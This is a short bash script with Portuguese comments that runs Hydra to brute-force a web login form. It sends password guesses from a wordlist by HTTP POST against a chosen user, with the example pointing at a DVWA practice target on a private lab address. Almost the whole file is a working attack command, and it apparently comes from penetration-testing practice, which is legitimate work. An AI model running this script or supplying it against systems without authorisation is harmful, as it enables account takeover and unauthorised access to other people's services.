#!/bin/bash
# web_form_brute_hydra.sh
# Uso: web_form_brute_hydra.sh <TARGET_URL> <FORM_PATH> <USER>
# Ex: web_form_brute_hydra.sh http://192.168.56.102 /dvwa/login.php admin
if [ "$#" -lt 2 ]; then
  echo "Uso: $0 <TARGET_URL> <FORM_PATH> <USER>"
  exit 1
fi
TARGET=$1
FORM=${2}
USER=${3:-admin}
WL_PASS="../wordlists/passwords.txt"

# Exemplificações de campos (ajuste de acordo com o form específico)
# Para DVWA por exemplo, o campo de usuário pode ser 'username' e senha 'password'.
# Use Burp Proxy para inspecionar o nome exato dos campos.
echo "[*] Iniciando brute-force em formulário web com Hydra"
hydra -l ${USER} -P ${WL_PASS} ${TARGET} http-post-form "${FORM}:username=^USER^&password=^PASS^:F=Login failed" -t 8 -w 10

# Atenção: ajustar a expressão do formulário (campo de sucesso/erro) conforme o formulário alvo.
